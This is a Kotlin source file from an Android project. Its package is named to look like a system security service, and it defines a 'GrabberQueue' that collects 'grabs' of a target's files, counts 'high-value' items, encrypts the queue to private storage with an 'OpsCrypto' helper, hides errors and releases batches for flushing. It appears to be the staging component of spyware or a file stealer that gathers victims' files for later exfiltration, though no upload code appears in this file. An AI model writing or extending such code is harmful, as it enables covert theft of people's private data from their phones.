package com.android.security.services.grabber

import android.content.Context
import com.android.security.services.crypto.OpsCrypto
import kotlinx.serialization.Serializable
import kotlinx.serialization.encodeToString
import kotlinx.serialization.json.Json
import java.io.File

@Serializable
data class QueuedGrab(
    val id: String,
    val target: String,
    val timestamp: Long,
    val fileCount: Int,
    val totalSize: Long,
    val highValueCount: Int,
    val summary: String,
    val encryptedData: String
)

object GrabberQueue {
    private const val QUEUE_FILE = "grabber_queue.dat"
    private const val MAX_QUEUED = 50
    private const val FLUSH_THRESHOLD = 10
    private val json = Json { ignoreUnknownKeys = true }

    private val queue = mutableListOf<QueuedGrab>()

    fun enqueue(ctx: Context, grab: QueuedGrab) {
        synchronized(queue) {
            queue.add(grab)
            if (queue.size > MAX_QUEUED) queue.removeAt(0)
            persist(ctx)
        }
    }

    fun getQueued(ctx: Context): List<QueuedGrab> {
        synchronized(queue) {
            if (queue.isEmpty()) load(ctx)
            return queue.toList()
        }
    }

    fun getQueuedCount(): Int = synchronized(queue) { queue.size }

    fun shouldFlush(): Boolean = synchronized(queue) { queue.size >= FLUSH_THRESHOLD }

    fun flush(ctx: Context): List<QueuedGrab> {
        synchronized(queue) {
            val batch = queue.toList()
            queue.clear()
            persist(ctx)
            return batch
        }
    }

    fun peek(ctx: Context): QueuedGrab? = synchronized(queue) {
        if (queue.isEmpty()) load(ctx)
        queue.firstOrNull()
    }

    fun getBatchSummary(ctx: Context): String {
        val items = getQueued(ctx)
        if (items.isEmpty()) return "No queued grabs"
        val totalFiles = items.sumOf { it.fileCount }
        val totalSize = items.sumOf { it.totalSize }
        val highValue = items.sumOf { it.highValueCount }
        val sizeStr = when {
            totalSize < 1024 -> "${totalSize}B"
            totalSize < 1024 * 1024 -> "${totalSize / 1024}KB"
            else -> "${totalSize / (1024 * 1024)}MB"
        }
        return "$totalFiles files ($highValue high-value) in ${items.size} batches — $sizeStr"
    }

    fun clearAll(ctx: Context) {
        synchronized(queue) {
            queue.clear()
            persist(ctx)
        }
    }

    private fun persist(ctx: Context) {
        try {
            val data = json.encodeToString(queue.toList())
            val encrypted = OpsCrypto.encrypt(data) ?: return
            File(ctx.filesDir, QUEUE_FILE).writeText(encrypted)
        } catch (_: Exception) {}
    }

    private fun load(ctx: Context) {
        try {
            val file = File(ctx.filesDir, QUEUE_FILE)
            if (!file.exists()) return
            val encrypted = file.readText()
            val decrypted = OpsCrypto.decrypt(encrypted) ?: return
            val items: List<QueuedGrab> = json.decodeFromString(decrypted)
            queue.addAll(items)
        } catch (_: Exception) {}
    }
}
